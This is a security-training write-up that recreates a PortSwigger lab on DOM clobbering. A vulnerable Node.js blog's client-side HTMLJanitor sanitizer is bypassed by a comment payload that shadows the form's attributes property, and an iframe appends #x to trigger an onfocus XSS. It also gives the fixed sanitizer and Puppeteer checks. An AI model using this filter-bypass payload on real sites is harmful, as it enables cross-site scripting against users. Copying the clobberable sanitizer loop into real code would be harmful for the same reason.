# Lab: Clobbering DOM attributes to bypass HTML filters

> **PortSwigger Web Security Academy — EXPERT** · white-box reimplementation (Node.js/Express + Docker)
>
> **Original lab URL:** https://portswigger.net/web-security/dom-based-vulnerabilities/dom-clobbering/lab-dom-clobbering-attributes-to-bypass-html-filters
> **Objective:** bypass an HTML filter (HTMLJanitor) using DOM clobbering to inject an `onfocus` handler that calls `print()`.

A hands-on, white-box recreation: instead of black-box clicking, you read the exact source that makes this lab solvable, trace the data flow, chain DOM clobbering with a client-side sanitizer bypass, and then reproduce the official solution against your own container.

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

| Service | URL | What it runs |
|---|---|---|
| `lab` | http://localhost:5100 | **Vulnerable** server (`server.js` + `janitor.js`) — attack this one |
| `lab-secure` | http://localhost:5101 | **Fixed** server (`secure-server.js` + `janitor-secure.js`) — compare, see the fixes |

No Docker? `npm install && PORT=5100 node server.js` (vulnerable) or `PORT=5101 node secure-server.js` (secure).

---

## 2. The challenge

The app is a **blog** with posts and a comment system. Comments allow HTML, but they are **sanitized client-side** by the **HTMLJanitor** library (`janitor.js`), which strips dangerous attributes like `onfocus`, `onclick`, `onerror`, etc.

The sanitizer iterates over each element's `attributes` property in a for-loop:

```js
var attrs = el.attributes;
for (var a = 0; a < attrs.length; a++) {
    // strip dangerous attributes...
}
```

**The vulnerability:** `element.attributes` is a **named property** on the DOM element. If an attacker injects a child element with `id="attributes"` (or `name="attributes"`), the browser's **DOM clobbering** mechanism shadows the native `NamedNodeMap` with the attacker-controlled element. The clobbered object has no numeric `length`, so the for-loop never executes — **all attributes survive unsanitized**.

---

## 3. Step-by-step solution (mirrors the official one)

### Step 1 — post the clobbering comment

Go to a blog post (e.g. post 3) and submit this comment:

```html
<form id=x tabindex=0 onfocus=print()><input id=attributes>
```

### Step 2 — understand why it bypasses the filter

When the browser parses the comment HTML:

```html
<form id="x" tabindex="0" onfocus="print()">
  <input id="attributes">
</form>
```

The `<input id="attributes">` becomes a **named property** on the `<form>` element: `form.attributes`. This **shadows** the native `NamedNodeMap` that would normally list the form's attributes (`id`, `tabindex`, `onfocus`).

The sanitizer's loop:

```js
var attrs = form.attributes;  // Returns the <input> element, NOT NamedNodeMap!
for (var a = 0; a < attrs.length; a++) {  // attrs.length === undefined -> loop never runs
    // strip dangerous attributes...
}
```

Since `attrs.length` is `undefined`, the condition `a < undefined` is always `false`, and the loop body never executes. **The `onfocus=print()` attribute survives.**

### Step 3 — trigger the exploit via iframe + URL fragment

The exploit server embeds the blog post in an iframe and appends `#x` to the URL after a delay:

```html
<iframe src="http://localhost:5100/post?postId=3"
        onload="setTimeout(()=>this.src=this.src+'#x',500)"></iframe>
```

1. The iframe loads the blog post with the malicious comment.
2. After 500ms, `#x` is appended to the iframe's URL.
3. The browser scrolls to and **focuses** the element with `id="x"` (the `<form>`).
4. The `onfocus` event fires → `print()` is called.

The 500ms delay ensures the comment is rendered before the fragment navigation triggers the focus event.

> **Note:** This lab only works in Chrome/Chromium. Firefox handles DOM clobbering of `attributes` differently.

---

## 4. White-box: what the vulnerable code actually looks like

### `janitor.js` (vulnerable sanitizer)

```js
function sanitizeElement(element) {
    // ... remove blocked tags ...

    var allElements = element.querySelectorAll('*');
    var elements = [element];
    for (var i = 0; i < allElements.length; i++) {
        elements.push(allElements[i]);
    }

    for (var e = 0; e < elements.length; e++) {
        var el = elements[e];

        // --- VULNERABLE CODE ---
        var attrs = el.attributes;  // CLOBBERABLE!
        for (var a = 0; a < attrs.length; a++) {
            var attrName = attrs[a].name.toLowerCase();
            if (BLOCKED_ATTRS.indexOf(attrName) !== -1) {
                el.removeAttribute(attrs[a].name);
            }
        }
        // --- END VULNERABLE CODE ---
    }
}
```

**Data flow of the attack:**

```
attacker comment
   │  <form id=x tabindex=0 onfocus=print()><input id=attributes>
   ▼
server stores raw HTML
   └─ POST /comment → comments[postId].push(rawHtml)
   ▼
blog post page
   └─ var rawComments = ["<form id=x ...><input id=attributes>"]
   └─ HTMLJanitor.sanitize(rawHtml) → client-side sanitization
        │
        ▼
   browser parses HTML
        └─ <form id=x> gets named child: form.attributes → <input> element
        └─ sanitizer reads form.attributes → gets <input>, not NamedNodeMap
        └─ form.attributes.length === undefined → filter loop skipped
        └─ onfocus=print() SURVIVES
   ▼
exploit server
   └─ <iframe src="...post?postId=3" onload="...src+='#x'">
   └─ #x fragment → browser focuses <form id=x>
   └─ onfocus fires → print() called  ← XSS achieved
```

---

## 5. DOM clobbering deep-dive

**DOM clobbering** is a technique where attacker-injected HTML creates named properties on DOM elements that shadow built-in properties or methods.

Common clobbering targets:

| Target | Clobbering element | Effect |
|---|---|---|
| `element.attributes` | `<input id="attributes">` inside the element | Sanitizer filter loop breaks |
| `element.id` | `<input name="id">` | Overwrites the element's id |
| `form.submit` | `<input name="submit">` | Shadows `form.submit()` method |
| `document.forms` | `<img name="forms">` | Can shadow `document.forms` collection |
| `window.variable` | `<img name="variable">` | Creates global variable via named access |

In this lab, the key insight is that `form.attributes` is a **named property access** on the form element. When a child element has `id="attributes"`, the HTML spec's named-property visibility algorithm makes `form.attributes` return the child `<input>` element instead of the native `NamedNodeMap`.

The sanitizer assumes `el.attributes` always returns a `NamedNodeMap` with a numeric `length` property. DOM clobbering breaks this assumption.

---

## 6. Verification with Puppeteer

The `tests/verify.js` script uses Puppeteer (headless Chromium) to automate the full verification:

```bash
cd tests
npm install
node verify.js
```

Expected output:

```
=== Lab: Clobbering DOM attributes to bypass HTML filters (EXPERT) ===
Using Puppeteer (headless Chrome) for browser-accurate testing

=== Testing VULNERABLE server (port 5100) ===
[OK]   Exploit comment posted successfully
[OK]   Clobbered <form id=x> exists in DOM
[OK]   onfocus attribute SURVIVED sanitization (DOM clobbering works)
[OK]   tabindex attribute survived
[OK]   <input id=attributes> is inside the form (clobbering element)
[OK]   form.attributes is CLOBBERED by <input id=attributes>
[OK]   print() was called via exploit chain (iframe + #x auto-focus)

=== Testing SECURE server (port 5101) ===
[OK]   onfocus attribute was STRIPPED by secure sanitizer
[OK]   print() was NOT called on secure server

=== Testing NORMAL page (no exploit) ===
[OK]   Blog home page loads
[OK]   Benign HTML comment renders correctly

========================================
RESULT: SOLVED (11 passed, 0 failed)
========================================
```

---

## 7. The fixes ([`janitor-secure.js`](janitor-secure.js))

The secure version (port **5101**) fixes the sanitizer by using `getAttributeNames()` instead of the clobberable `attributes` property:

```js
// VULNERABLE:
var attrs = el.attributes;          // can be clobbered by <input id=attributes>
for (var a = 0; a < attrs.length; a++) {
    var attrName = attrs[a].name.toLowerCase();
    // ...
}

// SECURE:
var attrNames = el.getAttributeNames();  // prototype method, immune to clobbering
for (var a = 0; a < attrNames.length; a++) {
    var attrName = attrNames[a].toLowerCase();
    if (BLOCKED_ATTRS.indexOf(attrName) !== -1) {
        el.removeAttribute(attrNames[a]);
    }
}
```

**Why this works:** `getAttributeNames()` is a method on `Element.prototype`. It cannot be shadowed by named DOM properties (which only affect instance-level named property access). Even if an attacker injects `<input id="getAttributeNames">`, calling `el.getAttributeNames()` still invokes the prototype method, not the clobbered property.

| Attack input | Vulnerable (5100) | Fixed (5101) |
|---|---|---|
| `<form id=x onfocus=print()><input id=attributes>` | **onfocus survives, print() fires** | onfocus stripped by `getAttributeNames()` |
| `<b>hello</b>` | renders as bold | renders as bold |
| `<script>alert(1)</script>` | script tag removed | script tag removed |

---

## 8. Learning checklist

- [ ] Explain what DOM clobbering is and how named properties shadow built-in DOM properties.
- [ ] Explain why `form.attributes` returns the `<input id="attributes">` element instead of the `NamedNodeMap`.
- [ ] Explain why the sanitizer's for-loop never executes when `attributes` is clobbered.
- [ ] Explain the full exploit chain: comment injection → DOM clobbering → sanitizer bypass → iframe + `#x` → `onfocus` → `print()`.
- [ ] Explain why `getAttributeNames()` is immune to DOM clobbering.
- [ ] Reproduce the official solution against `localhost:5100`.
- [ ] List other common DOM clobbering targets (`form.submit`, `document.forms`, etc.).

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../../README.md). Source: PortSwigger Web Security Academy — [Clobbering DOM attributes to bypass HTML filters](https://portswigger.net/web-security/dom-based-vulnerabilities/dom-clobbering/lab-dom-clobbering-attributes-to-bypass-html-filters).*
